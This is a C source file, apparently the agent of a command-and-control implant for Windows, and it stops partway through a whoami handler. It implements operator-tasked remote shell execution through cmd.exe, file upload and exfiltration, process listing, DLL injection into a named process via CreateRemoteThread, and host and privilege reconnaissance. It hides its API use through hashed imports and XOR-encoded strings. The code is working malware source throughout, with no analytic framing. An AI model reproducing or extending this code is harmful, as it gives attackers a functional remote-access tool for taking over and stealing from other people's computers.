#include "Command.h"
#include "Package.h"
#include "Resolve.h"
#include "Hashes.h"
#include "Transport.h"
#include <stdio.h>
#include <stdarg.h>
#include <tlhelp32.h>

extern UINT32   g_AgentID;
extern DWORD    g_SleepTime;
extern DWORD    g_Jitter;
extern BOOL     g_Connected;

#define COMMAND_COUNT 16
#define MAX_JOBS 16

typedef struct _JOB_PARAM {
    FnCommandHandler Function;
    PVOID            Data;
    UINT32           Length;
    UINT32           Endian;
    int              Slot;
} JOB_PARAM;

typedef struct _JOB_ENTRY {
    DWORD  ID;
    HANDLE Thread;
    LONG   Active;
    PVOID  Param;
} JOB_ENTRY;

static JOB_ENTRY g_Jobs[MAX_JOBS];
static DWORD     g_NextJob = 1;

VOID TaskParserNew(PTASK_PARSER Parser, PVOID Buffer, UINT32 Size, UINT32 Endian){
    Parser->Buffer = (PUCHAR)Buffer;
    Parser->Length = Size;
    Parser->Endian = Endian;
}

UINT32 TaskParserGetInt32(PTASK_PARSER Parser){
    if (Parser->Length < 4)
        return 0;

    PUCHAR B = Parser->Buffer;
    UINT32 val;

    if (Parser->Endian == ENDIAN_BIG)
        val = (B[0] << 24) | (B[1] << 16) | (B[2] << 8) | B[3];
    else
        val = (B[3] << 24) | (B[2] << 16) | (B[1] << 8) | B[0];

    Parser->Buffer += 4;
    Parser->Length -= 4;
    return val;
}

PCHAR TaskParserGetBytes(PTASK_PARSER Parser, PUINT32 OutSize){
    UINT32 sz = TaskParserGetInt32(Parser);

    if (sz == 0 || sz > Parser->Length){
        if (OutSize) *OutSize = 0;
        return NULL;
    }

    PCHAR ptr = (PCHAR)Parser->Buffer;
    Parser->Buffer += sz;
    Parser->Length -= sz;

    if (OutSize) *OutSize = sz;
    return ptr;
}

UINT32 DetectEndianness(PVOID Buffer, UINT32 Size){
    if (Size < 4)
        return ENDIAN_LITTLE;

    PUCHAR B = (PUCHAR)Buffer;
    UINT32 be = (B[0] << 24) | (B[1] << 16) | (B[2] << 8) | B[3];
    UINT32 le = (B[3] << 24) | (B[2] << 16) | (B[1] << 8) | B[0];

    if (be == COMMAND_NO_JOB || be == COMMAND_GET_JOB || be == COMMAND_OUTPUT)
        return ENDIAN_BIG;
    if (le == COMMAND_NO_JOB || le == COMMAND_GET_JOB || le == COMMAND_OUTPUT)
        return ENDIAN_LITTLE;

    return ENDIAN_LITTLE; // handler packer default
}

static int Append(char *buf, int cap, int pos, LPCSTR fmt, ...){
    if (cap <= 1)
        return 0;
    if (pos < 0 || pos >= cap - 1)
        return cap - 1;

    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf + pos, cap - pos, fmt, ap);
    va_end(ap);

    if (n < 0 || n >= cap - pos)
        return cap - 1;

    return pos + n;
}

static VOID SendText(LPCSTR msg){
    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    if (!pkg) return;
    PackageAddBytes(pkg, (PUCHAR)msg, strlen(msg));
    PackageTransmit(pkg, NULL, NULL);
}


VOID CommandShell(PTASK_PARSER Parser){
    typedef BOOL (WINAPI* fn_CreatePipe)(PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
    typedef BOOL (WINAPI* fn_SetHandleInformation)(HANDLE, DWORD, DWORD);
    typedef BOOL (WINAPI* fn_CreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    typedef BOOL (WINAPI* fn_ReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);
    typedef DWORD (WINAPI* fn_Wait)(HANDLE, DWORD);
    typedef HLOCAL (WINAPI* fn_Alloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI* fn_ReAlloc)(HLOCAL, SIZE_T, UINT);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32) return;

    fn_CreatePipe     pPipe    = (fn_CreatePipe)ResolveFuncH(k32, H_CreatePipe);
    fn_SetHandleInformation pSetInherit = (fn_SetHandleInformation)ResolveFuncH(k32, H_SetHandleInformation);
    fn_CreateProcessA pExec    = (fn_CreateProcessA)ResolveFuncH(k32, H_CreateProcessA);
    fn_ReadFile       pRead    = (fn_ReadFile)ResolveFuncH(k32, H_ReadFile);
    fn_Close          pClose   = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    fn_Wait           pWait    = (fn_Wait)ResolveFuncH(k32, H_WaitForSingleObject);
    fn_Alloc          pAlloc   = (fn_Alloc)ResolveFuncH(k32, H_LocalAlloc);
    fn_ReAlloc        pReAlloc = (fn_ReAlloc)ResolveFuncH(k32, H_LocalReAlloc);
    fn_Free           pFree    = (fn_Free)ResolveFuncH(k32, H_LocalFree);

    if (!pPipe || !pSetInherit || !pExec || !pRead || !pClose || !pWait || !pAlloc)
        return;

    UINT32  dwLen           = 0;
    PCHAR   Cmd             = NULL;
    HANDLE  hStdOutRd       = NULL;
    HANDLE  hStdOutWr       = NULL;
    HANDLE  hStdInRd        = NULL;
    HANDLE  hStdInWr        = NULL;
    CHAR    buf[4096]       = { 0 };

    PROCESS_INFORMATION pi  = { 0 };
    SECURITY_ATTRIBUTES sa  = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };
    STARTUPINFOA        si  = { 0 };

    Cmd = TaskParserGetBytes(Parser, &dwLen);
    if (!Cmd || dwLen == 0) return;

    int off = wsprintfA(buf, "cmd.exe /c ");
    if (dwLen >= sizeof(buf) - off) dwLen = sizeof(buf) - off - 1;
    memcpy(buf + off, Cmd, dwLen);

    if (!pPipe(&hStdInRd, &hStdInWr, &sa, 0))
        return;

    if (!pPipe(&hStdOutRd, &hStdOutWr, &sa, 0)){
        pClose(hStdInRd);
        pClose(hStdInWr);
        return;
    }

    pSetInherit(hStdInWr, HANDLE_FLAG_INHERIT, 0);
    pSetInherit(hStdOutRd, HANDLE_FLAG_INHERIT, 0);

    si.cb         = sizeof(STARTUPINFOA);
    si.dwFlags    = STARTF_USESTDHANDLES;
    si.hStdError  = hStdOutWr;
    si.hStdOutput = hStdOutWr;
    si.hStdInput  = hStdInRd;

    if (!pExec(NULL, buf, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)){
        pClose(hStdInRd);  pClose(hStdInWr);
        pClose(hStdOutRd); pClose(hStdOutWr);
        return;
    }

    pClose(hStdInWr);
    pClose(hStdOutWr);
    pClose(hStdInRd);

    PVOID  pOut     = pAlloc(LPTR, 1);
    DWORD  dwOut    = 0;
    UCHAR  tmp[1024];
    DWORD  dwRead   = 0;

    while (pRead(hStdOutRd, tmp, sizeof(tmp) - 1, &dwRead, NULL) && dwRead > 0){
        pOut = pReAlloc(pOut, dwOut + dwRead, LMEM_MOVEABLE | LMEM_ZEROINIT);
        if (!pOut) break;
        memcpy((PUCHAR)pOut + dwOut, tmp, dwRead);
        dwOut += dwRead;
    }

    pWait(pi.hProcess, INFINITE);

    PPACKAGE Pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(Pkg, (PUCHAR)pOut, dwOut);
    PackageTransmit(Pkg, NULL, NULL);

    pFree(pOut);
    pClose(hStdOutRd);
    pClose(pi.hProcess);
    pClose(pi.hThread);
}


VOID CommandUpload(PTASK_PARSER Parser){
    typedef HANDLE (WINAPI* fn_CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    typedef BOOL (WINAPI* fn_WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32) return;

    fn_CreateFileA pCreateFile = (fn_CreateFileA)ResolveFuncH(k32, H_CreateFileA);
    fn_WriteFile   pWrite      = (fn_WriteFile)ResolveFuncH(k32, H_WriteFile);
    fn_Close       pClose      = (fn_Close)ResolveFuncH(k32, H_CloseHandle);

    if (!pCreateFile || !pWrite || !pClose) return;

    UINT32  nameLen  = 0;
    UINT32  fileSize = 0;
    PCHAR   fileName = TaskParserGetBytes(Parser, &nameLen);
    PVOID   content  = TaskParserGetBytes(Parser, &fileSize);
    DWORD   written  = 0;

    if (!fileName || !content){
        SendText("upload: bad args");
        return;
    }

    CHAR nameBuf[MAX_PATH] = { 0 };
    if (nameLen >= sizeof(nameBuf)) nameLen = sizeof(nameBuf) - 1;
    memcpy(nameBuf, fileName, nameLen);

    HANDLE hFile = pCreateFile(nameBuf, GENERIC_WRITE, 0, NULL, CREATE_NEW, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE){
        SendText("upload: open failed");
        return;
    }

    if (!pWrite(hFile, content, fileSize, &written, NULL) || written != fileSize){
        pClose(hFile);
        SendText("upload: write failed");
        return;
    }
    pClose(hFile);

    PPACKAGE Pkg = PackageCreate(COMMAND_OUTPUT);
    char msg[512];
    int msgLen = wsprintfA(msg, "uploaded %s (%lu bytes)", nameBuf, written);
    PackageAddBytes(Pkg, (PUCHAR)msg, msgLen);
    PackageTransmit(Pkg, NULL, NULL);
}

VOID CommandDownload(PTASK_PARSER Parser){
    typedef HANDLE (WINAPI* fn_CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    typedef BOOL (WINAPI* fn_ReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef DWORD (WINAPI* fn_GetFileSize)(HANDLE, LPDWORD);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);
    typedef HLOCAL (WINAPI* fn_Alloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32) return;

    fn_CreateFileA pOpen  = (fn_CreateFileA)ResolveFuncH(k32, H_CreateFileA);
    fn_ReadFile    pRead  = (fn_ReadFile)ResolveFuncH(k32, H_ReadFile);
    fn_GetFileSize pSize  = (fn_GetFileSize)ResolveFuncH(k32, H_GetFileSize);
    fn_Close       pClose = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    fn_Alloc       pAlloc = (fn_Alloc)ResolveFuncH(k32, H_LocalAlloc);
    fn_Free        pFree  = (fn_Free)ResolveFuncH(k32, H_LocalFree);

    if (!pOpen || !pRead || !pSize || !pClose || !pAlloc || !pFree) return;

    UINT32 nameLen  = 0;
    PCHAR  fileName = TaskParserGetBytes(Parser, &nameLen);

    if (!fileName){
        SendText("download: bad args");
        return;
    }

    CHAR nameBuf[MAX_PATH] = { 0 };
    if (nameLen >= sizeof(nameBuf)) nameLen = sizeof(nameBuf) - 1;
    memcpy(nameBuf, fileName, nameLen);

    HANDLE hFile = pOpen(nameBuf, GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE){
        SendText("download: open failed");
        return;
    }

    DWORD fSize  = pSize(hFile, NULL);
    if (fSize == INVALID_FILE_SIZE){
        pClose(hFile);
        SendText("download: size failed");
        return;
    }

    PVOID fileBuf = pAlloc(LPTR, fSize ? fSize : 1);
    if (!fileBuf){
        pClose(hFile);
        SendText("download: alloc failed");
        return;
    }

    DWORD dwRead  = 0;
    if (!pRead(hFile, fileBuf, fSize, &dwRead, NULL) || dwRead != fSize){
        pClose(hFile);
        pFree(fileBuf);
        SendText("download: read failed");
        return;
    }
    pClose(hFile);

    PPACKAGE Pkg = PackageCreate(COMMAND_DOWNLOAD);
    PackageAddBytes(Pkg, (PUCHAR)nameBuf, strlen(nameBuf));
    PackageAddBytes(Pkg, fileBuf, dwRead);
    PackageTransmit(Pkg, NULL, NULL);

    pFree(fileBuf);
}

VOID CommandProcList(PTASK_PARSER Parser){

    typedef HANDLE (WINAPI* fn_Snapshot)(DWORD, DWORD);
    typedef BOOL (WINAPI* fn_ProcFirst)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL (WINAPI* fn_ProcNext)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL (WINAPI* fn_Close)(HANDLE);
    typedef HLOCAL (WINAPI* fn_Alloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI* fn_ReAlloc)(HLOCAL, SIZE_T, UINT);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32) return;

    fn_Snapshot  pSnapshot   = (fn_Snapshot)ResolveFuncH(k32, H_CreateToolhelp32Snapshot);
    fn_ProcFirst pProcFirst  = (fn_ProcFirst)ResolveFuncH(k32, H_Process32First);
    fn_ProcNext  pProcNext   = (fn_ProcNext)ResolveFuncH(k32, H_Process32Next);
    fn_Close     pCloseH     = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    fn_Alloc     pAlloc      = (fn_Alloc)ResolveFuncH(k32, H_LocalAlloc);
    fn_ReAlloc   pReAlloc    = (fn_ReAlloc)ResolveFuncH(k32, H_LocalReAlloc);
    fn_Free      pFreeM      = (fn_Free)ResolveFuncH(k32, H_LocalFree);

    if (!pSnapshot || !pProcFirst || !pProcNext || !pCloseH || !pAlloc)
        return;

    HANDLE hSnap = pSnapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE)
        return;

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);

    DWORD cap = 0x10000;
    PCHAR out = (PCHAR)pAlloc(LPTR, cap);
    if (!out) { pCloseH(hSnap); return; }

    int pos = wsprintfA(out, "PID    PPID   Name\n---    ----   ----\n");

    if (pProcFirst(hSnap, &pe)) {
        do {
            CHAR line[300];
            int n = wsprintfA(line, "%-6lu %-6lu %s\n", pe.th32ProcessID, pe.th32ParentProcessID, pe.szExeFile);

            if ((DWORD)(pos + n) >= cap) {
                cap *= 2;
                out = (PCHAR)pReAlloc(out, cap, LMEM_MOVEABLE);
                if (!out) break;
            }
            memcpy(out + pos, line, n);
            pos += n;
        } while (pProcNext(hSnap, &pe));
    }

    pCloseH(hSnap);

    if (out) {
        PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
        PackageAddBytes(pkg, (PUCHAR)out, pos);
        PackageTransmit(pkg, NULL, NULL);
        pFreeM(out);
    }
}

VOID CommandExit(PTASK_PARSER Parser){
    typedef VOID (WINAPI* fn_ExitProcess)(UINT);
    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32) return;
    fn_ExitProcess pExit = (fn_ExitProcess)ResolveFuncH(k32, H_ExitProcess);
    if (pExit) pExit(0);
}


VOID CommandInjectDLL(PTASK_PARSER Parser){
    typedef HANDLE (WINAPI* fn_OpenProcess)(DWORD, BOOL, DWORD);
    typedef LPVOID (WINAPI* fn_VirtualAllocEx)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL   (WINAPI* fn_WriteProcessMemory)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
    typedef HANDLE (WINAPI* fn_CreateRemoteThread)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef BOOL   (WINAPI* fn_Close)(HANDLE);
    typedef DWORD  (WINAPI* fn_Wait)(HANDLE, DWORD);
    typedef FARPROC (WINAPI* fn_GetProcAddress)(HMODULE, LPCSTR);
    typedef HMODULE (WINAPI* fn_GetModuleHandleA)(LPCSTR);

    typedef HANDLE (WINAPI* fn_Snapshot)(DWORD, DWORD);
    typedef BOOL   (WINAPI* fn_ProcFirst)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL   (WINAPI* fn_ProcNext)(HANDLE, LPPROCESSENTRY32);

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    if (!k32) return;

    fn_OpenProcess        pOpen      = (fn_OpenProcess)ResolveFuncH(k32, H_OpenProcess);
    fn_VirtualAllocEx     pVAlloc    = (fn_VirtualAllocEx)ResolveFuncH(k32, H_VirtualAllocEx);
    fn_WriteProcessMemory pWriteMem  = (fn_WriteProcessMemory)ResolveFuncH(k32, H_WriteProcessMemory);
    fn_CreateRemoteThread pRemote    = (fn_CreateRemoteThread)ResolveFuncH(k32, H_CreateRemoteThread);
    fn_Close              pClose     = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    fn_Wait               pWait      = (fn_Wait)ResolveFuncH(k32, H_WaitForSingleObject);
    fn_GetProcAddress     pGPA       = (fn_GetProcAddress)ResolveFuncH(k32, H_GetProcAddress);
    fn_GetModuleHandleA   pGMH       = (fn_GetModuleHandleA)ResolveFuncH(k32, H_GetModuleHandleA);

    fn_Snapshot           pSnap      = (fn_Snapshot)ResolveFuncH(k32, H_CreateToolhelp32Snapshot);
    fn_ProcFirst          pFirst     = (fn_ProcFirst)ResolveFuncH(k32, H_Process32First);
    fn_ProcNext           pNext      = (fn_ProcNext)ResolveFuncH(k32, H_Process32Next);

    if (!pOpen || !pVAlloc || !pWriteMem || !pRemote || !pClose || !pWait || !pGPA || !pGMH)
        return;

    UINT32 nameLen = 0;
    UINT32 dllLen  = 0;
    PCHAR  procName = TaskParserGetBytes(Parser, &nameLen);
    PCHAR  dllPath  = TaskParserGetBytes(Parser, &dllLen);

    if (!dllPath || dllLen == 0) return;

    CHAR dllBuf[MAX_PATH] = { 0 };
    if (dllLen >= sizeof(dllBuf)) dllLen = sizeof(dllBuf) - 1;
    memcpy(dllBuf, dllPath, dllLen);

    DWORD dwPid = 0;

    if (procName && nameLen > 0) {
        CHAR nameBuf[MAX_PATH] = { 0 };
        if (nameLen >= sizeof(nameBuf)) nameLen = sizeof(nameBuf) - 1;
        memcpy(nameBuf, procName, nameLen);

        if (pSnap && pFirst && pNext) {
            HANDLE hSnap = pSnap(TH32CS_SNAPPROCESS, 0);
            if (hSnap != INVALID_HANDLE_VALUE) {
                PROCESSENTRY32 pe;
                pe.dwSize = sizeof(pe);

                if (pFirst(hSnap, &pe)) {
                    do {
                        BOOL match = TRUE;
                        for (int k = 0; nameBuf[k] || pe.szExeFile[k]; k++) {
                            CHAR a = nameBuf[k];
                            CHAR b = pe.szExeFile[k];
                            if (!a || !b) { match = FALSE; break; }
                            if (a >= 'A' && a <= 'Z') a += 32;
                            if (b >= 'A' && b <= 'Z') b += 32;
                            if (a != b) { match = FALSE; break; }
                        }
                        if (match) {
                            dwPid = pe.th32ProcessID;
                            break;
                        }
                    } while (pNext(hSnap, &pe));
                }
                pClose(hSnap);
            }
        }
    }

    if (dwPid == 0) {
        PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
        char err[] = "inject: target not found";
        PackageAddBytes(pkg, (PUCHAR)err, sizeof(err) - 1);
        PackageTransmit(pkg, NULL, NULL);
        return;
    }

    HANDLE hProc = pOpen(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, dwPid);
    if (!hProc || hProc == INVALID_HANDLE_VALUE) {
        PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
        char err[] = "inject: openprocess failed";
        PackageAddBytes(pkg, (PUCHAR)err, sizeof(err) - 1);
        PackageTransmit(pkg, NULL, NULL);
        return;
    }

    SIZE_T pathSize = strlen(dllBuf) + 1;
    LPVOID pRemoteBuf = pVAlloc(hProc, NULL, pathSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemoteBuf) {
        pClose(hProc);
        PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
        char err[] = "inject: virtualallocex failed";
        PackageAddBytes(pkg, (PUCHAR)err, sizeof(err) - 1);
        PackageTransmit(pkg, NULL, NULL);
        return;
    }

    if (!pWriteMem(hProc, pRemoteBuf, dllBuf, pathSize, NULL)) {
        pClose(hProc);
        PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
        char err[] = "inject: writeprocessmemory failed";
        PackageAddBytes(pkg, (PUCHAR)err, sizeof(err) - 1);
        PackageTransmit(pkg, NULL, NULL);
        return;
    }

    UCHAR sK32[] = { 0xE4,0xEA,0xFD,0xE1,0xEA,0xE3,0xBC,0xBD,0xA1,0xEB,0xE3,0xE3,0x00 };
    for (int i = 0; i < 12; i++) sK32[i] ^= 0x8F;

    UCHAR sLL[] = { 0xC3,0xE0,0xEE,0xEB,0xC3,0xE6,0xED,0xFD,0xEE,0xFD,0xF6,0xCE,0x00 };
    for (int i = 0; i < 12; i++) sLL[i] ^= 0x8F;

    HMODULE hK32Remote = pGMH((LPCSTR)sK32);
    FARPROC pLoadLib = pGPA(hK32Remote, (LPCSTR)sLL);

    HANDLE hThread = pRemote(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)pLoadLib, pRemoteBuf, 0, NULL);
    if (!hThread) {
        pClose(hProc);
        PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
        char err[] = "inject: createremotethread failed";
        PackageAddBytes(pkg, (PUCHAR)err, sizeof(err) - 1);
        PackageTransmit(pkg, NULL, NULL);
        return;
    }

    pWait(hThread, 5000);
    pClose(hThread);
    pClose(hProc);

    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    char msg[512];
    int n = wsprintfA(msg, "injected %s into pid %lu", dllBuf, dwPid);
    PackageAddBytes(pkg, (PUCHAR)msg, n);
    PackageTransmit(pkg, NULL, NULL);
}

static PCHAR ArchName(WORD a){
    switch (a){
        case 0:  return "x86";
        case 9:  return "x64";
        case 5:  return "ARM";
        case 12: return "ARM64";
        case 6:  return "IA64";
        default: return "?";
    }
}

VOID CommandSysInfo(PTASK_PARSER Parser){
    typedef ULONGLONG (WINAPI* fn_GetTickCount64)(VOID);
    typedef VOID   (WINAPI* fn_GetNativeSystemInfo)(LPSYSTEM_INFO);
    typedef VOID   (WINAPI* fn_RtlGetVersion)(POSVERSIONINFOEXW);
    typedef DWORD  (WINAPI* fn_GetCurrentProcessId)(VOID);
    typedef BOOL   (WINAPI* fn_GlobalMemoryStatusEx)(LPMEMORYSTATUSEX);
    typedef BOOL   (WINAPI* fn_OpenProcessToken)(HANDLE, DWORD, PHANDLE);
    typedef BOOL   (WINAPI* fn_GetTokenInformation)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
    typedef BOOL   (WINAPI* fn_GetComputerNameExA)(COMPUTER_NAME_FORMAT, LPSTR, LPDWORD);
    typedef BOOL   (WINAPI* fn_Close)(HANDLE);
    typedef HLOCAL (WINAPI* fn_Alloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);

    HMODULE k32   = ResolveModuleH(H_KERNEL32);
    HMODULE ntdll = ResolveModuleH(H_NTDLL);
    HMODULE adv   = ResolveModuleH(H_ADVAPI32);
    if (!k32 || !ntdll) return;

    fn_GetTickCount64      pTick    = (fn_GetTickCount64)ResolveFuncH(k32, H_GetTickCount64);
    fn_GetNativeSystemInfo pSysInfo = (fn_GetNativeSystemInfo)ResolveFuncH(k32, H_GetNativeSystemInfo);
    fn_RtlGetVersion       pOsVer   = (fn_RtlGetVersion)ResolveFuncH(ntdll, H_RtlGetVersion);
    fn_GetCurrentProcessId pPid     = (fn_GetCurrentProcessId)ResolveFuncH(k32, H_GetCurrentProcessId);
    fn_GlobalMemoryStatusEx pMem    = (fn_GlobalMemoryStatusEx)ResolveFuncH(k32, H_GlobalMemoryStatusEx);
    fn_GetComputerNameExA  pComp    = (fn_GetComputerNameExA)ResolveFuncH(k32, H_GetComputerNameExA);
    fn_Close               pClose   = (fn_Close)ResolveFuncH(k32, H_CloseHandle);

    fn_OpenProcessToken    pOpenTok = adv ? (fn_OpenProcessToken)ResolveFuncH(adv, H_OpenProcessToken) : NULL;
    fn_GetTokenInformation pGetTok  = adv ? (fn_GetTokenInformation)ResolveFuncH(adv, H_GetTokenInformation) : NULL;

    CHAR out[4096];
    int  pos = 0;

    CHAR host[256] = { 0 };
    if (pComp){
        DWORD n = sizeof(host);
        if (pComp(ComputerNameNetBIOS, host, &n))
            pos += wsprintfA(out + pos, "host      : %s\n", host);
    }

    if (pOsVer){
        OSVERSIONINFOEXW ov = { 0 };
        ov.dwOSVersionInfoSize = sizeof(ov);
        pOsVer(&ov);
        pos += wsprintfA(out + pos, "os        : %lu.%lu build %lu\n", ov.dwMajorVersion, ov.dwMinorVersion, ov.dwBuildNumber);
    }

    SYSTEM_INFO si = { 0 };
    if (pSysInfo){
        pSysInfo(&si);
        pos += wsprintfA(out + pos, "arch      : %s\n", ArchName(si.wProcessorArchitecture));
        pos += wsprintfA(out + pos, "cpus      : %lu\n", si.dwNumberOfProcessors);
    }

    if (pMem){
        MEMORYSTATUSEX ms = { 0 };
        ms.dwLength = sizeof(ms);
        if (pMem(&ms)){
            pos += wsprintfA(out + pos, "mem total : %lu MB\n", (DWORD)(ms.ullTotalPhys >> 20));
            pos += wsprintfA(out + pos, "mem avail : %lu MB\n", (DWORD)(ms.ullAvailPhys >> 20));
        }
    }

    if (pTick)
        pos += wsprintfA(out + pos, "uptime    : %lu sec\n", (DWORD)(pTick() / 1000));
    if (pPid)
        pos += wsprintfA(out + pos, "pid       : %lu\n", pPid());

    if (pOpenTok && pGetTok && pClose){
        HANDLE hTok = NULL;
        if (pOpenTok((HANDLE)-1, TOKEN_QUERY, &hTok)){
            TOKEN_ELEVATION te = { 0 };
            DWORD rl = 0;
            if (pGetTok(hTok, (TOKEN_INFORMATION_CLASS)20, &te, sizeof(te), &rl))
                pos += wsprintfA(out + pos, "elevated  : %s\n", te.TokenIsElevated ? "yes" : "no");
            pClose(hTok);
        }
    }

    PPACKAGE pkg = PackageCreate(COMMAND_OUTPUT);
    PackageAddBytes(pkg, (PUCHAR)out, pos);
    PackageTransmit(pkg, NULL, NULL);
}

static PCHAR IntegrityName(DWORD rid){
    switch (rid){
        case 0x0000: return "Untrusted";
        case 0x1000: return "Low";
        case 0x2000: return "Medium";
        case 0x2100: return "Medium Plus";
        case 0x3000: return "High";
        case 0x4000: return "System";
        case 0x5000: return "Protected";
        default:     return "?";
    }
}

VOID CommandWhoami(PTASK_PARSER Parser){
    typedef HANDLE (WINAPI* fn_GetCurrentProcess)(VOID);
    typedef BOOL   (WINAPI* fn_OpenProcessToken)(HANDLE, DWORD, PHANDLE);
    typedef BOOL   (WINAPI* fn_GetTokenInformation)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
    typedef BOOL   (WINAPI* fn_ConvertSidToStringSidA)(PSID, LPSTR*);
    typedef BOOL   (WINAPI* fn_LookupPrivilegeNameA)(LPCSTR, PLUID, LPSTR, LPDWORD);
    typedef BOOL   (WINAPI* fn_LookupAccountSidA)(LPCSTR, PSID, LPSTR, LPDWORD, LPSTR, LPDWORD, PSID_NAME_USE);
    typedef PDWORD (WINAPI* fn_GetSidSubAuthority)(PSID, DWORD);
    typedef PUCHAR (WINAPI* fn_GetSidSubAuthorityCount)(PSID);
    typedef BOOL   (WINAPI* fn_Close)(HANDLE);
    typedef HLOCAL (WINAPI* fn_Alloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI* fn_Free)(HLOCAL);

    HMODULE k32 = ResolveModuleH(H_KERNEL32);
    HMODULE adv = ResolveModuleH(H_ADVAPI32);
    if (!k32 || !adv) return;

    fn_GetCurrentProcess    pGetProc = (fn_GetCurrentProcess)ResolveFuncH(k32, H_GetCurrentProcess);
    fn_Close                pClose   = (fn_Close)ResolveFuncH(k32, H_CloseHandle);
    fn_Alloc                pAlloc   = (fn_Alloc)ResolveFuncH(k32, H_LocalAlloc);
    fn_Free                 pFree    = (fn_Free)ResolveFuncH(k32, H_LocalFree);

    fn_OpenProcessToken     pOpenTok  = (fn_OpenProcessToken)ResolveFuncH(adv, H_OpenProcessToken);
    fn_GetTokenInformation  pGetTok   = (fn_GetTokenInformation)ResolveFuncH(adv, H_GetTokenInformation);
    fn_ConvertSidToStringSidA pSid2Str = (fn_ConvertSidToStringSidA)ResolveFuncH(adv, H_ConvertSidToStringSidA);
    fn_LookupPrivilegeNameA pPrivName = (fn_LookupPrivilegeNameA)ResolveFuncH(adv, H_LookupPrivilegeNameA);
    fn_LookupAccountSidA    pLookAcc  = (fn_LookupAccountSidA)ResolveFuncH(adv, H_LookupAccountSidA);
    fn_GetSidSubAuthority   pSidSub   = (fn_GetSidSubAuthority)ResolveFuncH(adv, H_GetSidSubAuthority);
    fn_GetSidSubAuthorityCount pSidCnt = (fn_GetSidSubAuthorityCount)ResolveFuncH(adv, H_GetSidSubAuthorityCount);

    if (!pOpenTok || !pGetTok || !pAlloc || !pFree) return;

    HANDLE hProc = pGetProc ? pGetProc() : (HANDLE)-1;
    HANDLE hTok  = NULL;
    if (!pOpenTok(hProc, TOKEN_QUERY, &hTok))
        return;

    PVOID buf = pAlloc(LPTR, 65536);
    if (!buf){ pClose(hTok); return; }
    DWORD len = 65536;

    CHAR out[8192];
    int  pos = 0;

    if (pGetTok(hTok, (TOKEN_INFORMATION_CLASS)1, buf, len, &len)){
        TOKEN_USER *tu = (TOKEN_USER*)buf;

        CHAR name[256] = { 0 }, domain[256] = { 0 };
        SID_NAME_USE use;
        DWORD nl = sizeof(name), dl = sizeof(domain);
        if (pLookAcc && pLookAcc(NULL, tu->User.Sid, name, &nl, domain, &dl, &use))
            pos += wsprintfA(out + pos, "user      : %s\\%s\n", domain, name);

        if (pSid2Str){
            LPSTR sid = NULL;
            if (pSid2Str(tu->User.Sid, &sid)){
                pos += wsprintfA(out + pos, "sid       : %s\n", sid);
                pFree(sid);
            }
        }
        len = 65536;
    }

